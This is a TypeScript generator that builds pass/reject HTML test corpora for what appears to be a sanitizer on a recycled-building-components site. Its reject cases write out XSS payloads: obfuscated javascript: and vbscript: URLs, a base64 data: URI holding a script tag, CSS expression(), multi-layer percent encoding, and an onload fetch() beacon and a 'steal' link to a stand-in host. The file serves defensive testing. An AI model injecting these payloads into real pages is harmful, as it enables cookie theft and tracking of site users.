import { writeFileSync, mkdirSync } from 'node:fs';
import { resolve, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import type { Corpus, Fragment } from './types';

const __dirname = dirname(fileURLToPath(import.meta.url));
const OUT_DIR = resolve(__dirname, '../../data');

const BRAND_COLORS = ['#0F766E', 'rgb(15, 118, 110)', '#B45309', 'hsl(210, 40%, 30%)'];
const FONT_SIZES = ['14px', '16px', '1.25rem', '20px'];
const FONT_FAMILIES = [
  '"PingFang SC", "Microsoft YaHei", sans-serif',
  'Georgia, "Times New Roman", serif',
  'system-ui, -apple-system, sans-serif',
];
const IMAGE_URLS = [
  'http://image-cdn.example.com/recycle/beam-01.jpg',
  'http://image-cdn.example.com/recycle/column-02.png',
  'https://files.example.com/reports/q3-inspection.pdf',
];
const INTERNAL_PATHS = ['/listing/RC-2026-001', '/detail?part=slab-08', '/about'];

function pad(index: number): string {
  return String(index).padStart(4, '0');
}

/** 合法片段：品牌色 / 字号 / 字体族 / 图床 / 站内链接，覆盖等价写法与属性顺序变化。 */
function buildLegal(index: number): Fragment {
  const color = BRAND_COLORS[index % BRAND_COLORS.length];
  const size = FONT_SIZES[index % FONT_SIZES.length];
  const family = FONT_FAMILIES[index % FONT_FAMILIES.length];
  const image = IMAGE_URLS[index % IMAGE_URLS.length];
  const internal = INTERNAL_PATHS[index % INTERNAL_PATHS.length];
  const variants: Array<() => string> = [
    () =>
      `<p style='color:${color};font-size:${size};font-family:${family}'>构件 RC-${pad(index)}：长 3200mm，检测结论合格</p>`,
    () =>
      `<div style='font-family: ${family}; font-size: ${size}; color: ${color}'><span style='color:${color}'>原建筑位置：3 号厂房二层</span></div>`,
    () =>
      `<img src='${image}' alt='回收构件照片' style='padding:4px;margin:2px' /><a href='${internal}' style='text-align:center'>查看同批次构件</a>`,
    () =>
      `<figure style='background-image:url("${image}");background-color:${color}'><figcaption style='font-size:${size}'>检测报告附图</figcaption></figure>`,
    () =>
      `<h3 style='font-weight:700;font-style:italic;text-decoration:underline'>梁柱节点 ${pad(index)}</h3><small style='line-height:1.6'>来源：拆除回收</small>`,
    () =>
      `<a href='${INTERNAL_PATHS[(index + 1) % INTERNAL_PATHS.length]}' style='color:${BRAND_COLORS[(index + 2) % 4]};font-size:${size}'>站内详情入口</a>`,
  ];
  return {
    id: `L${pad(index)}`,
    expectation: 'pass',
    threat: 'legal',
    html: variants[index % variants.length](),
  };
}

const CTRL = '\u0000\u0001\u0008';

/** 四类混淆手法，作用在协议/主机/样式关键字上。 */
function obfuscateProtocol(scheme: string, mode: number): string {
  const lower = scheme.toLowerCase();
  switch (mode % 4) {
    case 0: // 大小写混写
      return lower.split('').map((c, i) => (i % 2 ? c.toUpperCase() : c)).join('');
    case 1: // 空白与控制字符插入
      return `${lower.slice(0, 4)}\t${CTRL}${lower.slice(4)}`;
    case 2: // CSS 转义风格（反斜杠 + 十六进制）
      return `j\\61 vasc\\72 ipt`;
    default: // 多层百分号编码
      return encodeURIComponent(encodeURIComponent(`${lower}:alert(1)`));
  }
}

function nestedEncode(input: string, layers: number): string {
  let out = input;
  for (let i = 0; i < layers; i += 1) out = encodeURIComponent(out);
  return out;
}

/** 可疑片段：每个都携带一个明确违规点，期望退回，且触发点可复核。 */
function buildSuspicious(index: number): Fragment {
  const mode = index % 8;
  const id = `S${pad(index)}`;
  switch (mode) {
    case 0: {
      const scheme = obfuscateProtocol('javascript', index);
      return {
        id, expectation: 'reject', threat: 'javascript-href-obfuscated',
        html: `<a href="${scheme}:alert(document.cookie)" style="color:#0F766E">构件尺寸说明</a>`,
      };
    }
    case 1:
      return {
        id, expectation: 'reject', threat: 'data-uri-href',
        html: `<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">检测结论</a>`,
      };
    case 2: {
      const evil = nestedEncode('javascript:alert(1)', 3);
      return {
        id, expectation: 'reject', threat: 'triple-encoded-javascript',
        html: `<a href="${evil}">原建筑位置标记</a>`,
      };
    }
    case 3:
      return {
        id, expectation: 'reject', threat: 'external-host-background',
        html: `<div style="background-image:url('http://evil-tracker.example.net/pixel.png')">回收编号 RC-${pad(index)}</div>`,
      };
    case 4:
      return {
        id, expectation: 'reject', threat: 'expression-css',
        html: `<p style="width:expression(alert(1));color:#0F766E">尺寸 3200mm</p>`,
      };
    case 5: {
      const scheme = obfuscateProtocol('vbscript', index);
      return {
        id, expectation: 'reject', threat: 'vbscript-url-css-escape',
        html: `<div style="background-image:url('${scheme}:msgbox(1)')">检测合格</div>`,
      };
    }
    case 6:
      return {
        id, expectation: 'reject', threat: 'event-handler-attr',
        html: `<img src="http://image-cdn.example.com/recycle/beam-01.jpg" onload="fetch('http://evil-tracker.example.net/beacon')" alt="构件" />`,
      };
    default: {
      const evil = nestedEncode('http://evil-tracker.example.net/steal?c=1', 2);
      return {
        id, expectation: 'reject', threat: 'double-encoded-external-host',
        html: `<a href="${evil}">审核备注链接</a>`,
      };
    }
  }
}

export function generateCorpus(baseCount = 240, legalRatio = 0.5, suspiciousPeak = false): Corpus {
  const fragments: Fragment[] = [];
  const legalCount = Math.round(baseCount * legalRatio);
  const suspiciousCount = baseCount - legalCount;
  for (let i = 0; i < legalCount; i += 1) fragments.push(buildLegal(i));
  for (let i = 0; i < suspiciousCount; i += 1) {
    const fragment = buildSuspicious(i);
    if (suspiciousPeak) {
      fragment.id = `SP${pad(i)}`;
    }
    fragments.push(fragment);
  }
  return {
    generatedAt: new Date().toISOString(),
    baseCount,
    fragments,
  };
}

function main(): void {
  mkdirSync(OUT_DIR, { recursive: true });
  const base = generateCorpus(240, 0.5, false);
  const triple = generateCorpus(720, 0.4, true);
  writeFileSync(resolve(OUT_DIR, 'corpus-base.json'), JSON.stringify(base, null, 2));
  writeFileSync(resolve(OUT_DIR, 'corpus-triple.json'), JSON.stringify(triple, null, 2));
  const baseLegal = base.fragments.filter((f) => f.expectation === 'pass').length;
  const tripleSuspicious = triple.fragments.filter((f) => f.expectation === 'reject').length;
  console.log(
    `base=${base.fragments.length} (legal=${baseLegal}), triple=${triple.fragments.length} (suspicious=${tripleSuspicious}, ${((tripleSuspicious / triple.fragments.length) * 100).toFixed(1)}%)`,
  );
}

if (process.argv[1] && fileURLToPath(import.meta.url) === process.argv[1]) {
  main();
}
